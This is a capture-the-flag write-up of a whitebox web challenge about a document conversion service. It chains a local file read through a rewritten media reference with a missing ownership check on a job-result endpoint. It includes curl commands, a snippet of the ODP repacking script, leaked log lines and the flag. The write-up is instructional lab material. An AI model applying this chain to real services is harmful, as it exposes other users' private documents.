---
title: "Log read plus IDOR | BSides Algiers 2k26 Sing the Access writeup"
summary: "A challenge about stealing someone else's private document from a document conversion service. A record of rewriting a reference inside a document to read the worker log, then using a job ID found there to fetch a conversion result from an endpoint that does not check ownership."
comment: "You can read the logs, you can find the job ID, and there's an endpoint that doesn't check the owner. Small holes become a big one once they connect."
---

A writeup of "Sing the Access", a web challenge from BSides Algiers 2k26 CTF. It chains two bugs: one that lets you read the worker log, and a fetch endpoint that does not check ownership.

> whoever keeps uploading the company presentations to random online converters please stop

- Target: a per-team instance (`https://<random>-web-sing-the-access.instances.bsides.shellmates.club/`, deleted after about 30 minutes)
- Files: `dist.zip` (full source of "Ghostwriter", a Flask document conversion service)
- Tags: whitebox
- Flag: `shellmates{GH0STWR1T3R_SA1D_Y0UR_D0CUM3NTS_W3R3_C0NF1D3NT1AL}`

## First look

A service where you upload an ODP / PPTX document and convert it to the other format. Conversion is done by a "worker" (the conversion process) running in the background.

The flag is placed in `app/seed.py`. It goes into the last slide of `bureau-closed-session.odp`, a private document belonging to Sarah (the president).

```python
Slide(
    title="Document control",
    bullets=[
        "Classification: bureau only, sharing disabled in Ghostwriter",
        f"Copy watermark: {config.COPY_WATERMARK}",   # ← contents of GW_FLAG / flag.txt
```

The same `seed.py` queues two conversion jobs at startup. One of them converts Sarah's document to PPTX. In other words, **a conversion result containing the flag already exists on the server**.

Only one evaluation user can log in (`app/seed.py` and `app/config.py`).

```python
EVALUATION_EMAIL = "yacine.b@shellmates.club"
DEMO_PASSWORD = os.environ.get("GW_DEMO_PASSWORD", "ghostwriter")
```

There are two endpoints to fetch conversion results.

`app/api/artifacts.py` (fetch by artifact ID; checks ownership):

```python
if not models.can_download_artifact(conn, user, art):
    return api_error("artifact_forbidden", ...)
```

`app/api/conversions.py` (fetch by job ID):

```python
@bp.get("/<job_id>/result")
def job_result(job_id: str):
    job = models.job(conn, job_id)
    if job is None or job["workspace_id"] != user["workspace_id"]:   # only checks same workspace
        return api_error("job_not_found", ...)
    rows = models.artifacts_for_job(conn, job_id)
    art = rows[-1]
    payload = storage.read(art["storage_ref"])                        # no ownership check
```

On the worker side (`app/worker/resolver.py`), image and audio references inside the document are resolved and embedded into the conversion result.

```python
if absolute:
    candidate = _walk(root, [], parts)        # references starting with "/" resolve from the worker root
...
elif resolved == root or root in resolved.parents:
    resolution = WORKER_RESOURCE              # reads it even outside the document, as long as it is inside the root
```

The worker root (`/srv/worker`) contains the conversion log `var/log/conversion.log`. For each job, `app/worker/runner.py` writes the job ID and requester there.

```python
namespace.log_line(
    f"[info] job={job_id} claimed "
    f"requester={requester['email'] ...} source={source_doc['filename'] ...} ..."
)
```

## The bug

We chain two bugs.

1. **Files under the worker root can be read.** If a reference inside the document is set to `/var/log/conversion.log`, the worker embeds its own log into the conversion result as an "audio file". The log contains other users' job IDs.
2. **`/api/conversions/<job_id>/result` does not check ownership.** This is an IDOR (a bug where knowing an ID lets you take someone else's data). Job IDs are random and cannot be guessed, but step 1 leaks them from the log.

The challenge name is a play on "Sign the Access". It was not about signed URLs. It was about "the access check being on only one of the endpoints".

## Solution

1. Log in with the evaluation account. The email and password were the source defaults (above), and they worked as is.

   ```
   curl -c jar $B/session --data-urlencode email=yacine.b@shellmates.club --data-urlencode password=ghostwriter
   ```

2. Download your own document `media-showcase.odp`. The ID is in the list from `GET /api/documents` (`doc_rfw65iwgwxzn` on this instance).

   ```
   curl -b jar $B/api/documents/doc_rfw65iwgwxzn/content -o media-showcase.odp
   ```

3. In its `content.xml`, change the first `xlink:href="Media/chime.wav"` to `xlink:href="/var/log/conversion.log"` and repack the ZIP (`mk.py`). Fixing a document you know works is faster than building an ODP from scratch.

4. Upload the modified document and request conversion to PPTX.

   ```
   curl -b jar -F "file=@x1.odp;filename=x1.odp" $B/api/documents          # → document ID
   curl -b jar -H 'Content-Type: application/json' \
        -d '{"document_id":"<document ID>","target_format":"pptx"}' $B/api/conversions   # → job ID
   ```

5. Download the result of your own job and read `ppt/media/conversion.log`. It contains Sarah's job ID, `job_8xpmv6w7dzvy`.

6. Fetch the result with that ID. There is no ownership check, so it succeeds (200).

   ```
   curl -b jar $B/api/conversions/job_8xpmv6w7dzvy/result -o bureau.pptx
   ```

7. The flag is in `ppt/slides/slide6.xml` of `bureau.pptx`.

## Key parts of the script and the result

The script is `mk.py`. I put the downloaded documents and conversion results in a folder called `dl/`.

The key part of `mk.py` (swap one reference and repack; only `mimetype` stays uncompressed):

```python
t = t.replace('xlink:href="%s"' % hs[0], 'xlink:href="%s"' % ref, 1)
zo.writestr(i, d, zipfile.ZIP_STORED if i.filename == 'mimetype' else zipfile.ZIP_DEFLATED)
```

```
python3 -I mk.py ../dl/media-showcase.odp ../dl/x1.odp /var/log/conversion.log
```

The log inside the conversion result (`x1.pptx`):

```
$ unzip -p x1.pptx ppt/media/conversion.log
2026-12-19T05:34:15+00:00 [info] worker gw-conv-01 online, engine 4.2.1
2026-12-19T05:34:15+00:00 [info] resource root /srv/worker
...
2026-12-19T05:34:15+00:00 [info] job=job_uaqavtcz7vge claimed requester=yacine.b@shellmates.club source=media-showcase.odp odp->pptx
2026-12-19T05:34:15+00:00 [info] job=job_uaqavtcz7vge resources package-media=3 worker-resource=1
2026-12-19T05:34:15+00:00 [info] job=job_uaqavtcz7vge succeeded embedded=4/4
2026-12-19T05:34:15+00:00 [info] job=job_8xpmv6w7dzvy claimed requester=s.meziane@shellmates.club source=bureau-closed-session.odp odp->pptx
2026-12-19T05:34:15+00:00 [info] job=job_8xpmv6w7dzvy succeeded embedded=0/0
2026-12-19T05:35:16+00:00 [info] job=job_yvr6e928kadc claimed requester=yacine.b@shellmates.club source=x1.odp odp->pptx
```

`ppt/slides/slide6.xml` in `bureau.pptx`:

```
Copy watermark: shellmates{GH0STWR1T3R_SA1D_Y0UR_D0CUM3NTS_W3R3_C0NF1D3NT1AL}
```

## Pitfalls and takeaways

- The challenge text did not give a target. The host name I guessed (`web-sing-the-access.challenges…`) returned 404. CTFd challenges of type `docker` use per-team instances launched from the scoreboard.
- The source is almost 4,900 lines, and many comments flatly claim "this is safe". Instead of trusting comments, it was faster to compare: **when two endpoints fetch the same thing, do both have the check?**
- Job IDs are random and cannot be guessed. But "unguessable IDs" are not a defense. Once another bug (here, the log read) leaks them, it is over.
- The worker's reference resolution was built to "never leave the root". But inside the root there was a log with other users' information. Look not only at "how far can we read" but also at "what is inside the readable range".
- The conversion diagnostics (`diagnostics` from `GET /api/conversions/<job_id>`) show how each reference was resolved (`"resolution":"worker-resource"`). You can check there whether a reference you tried actually worked.
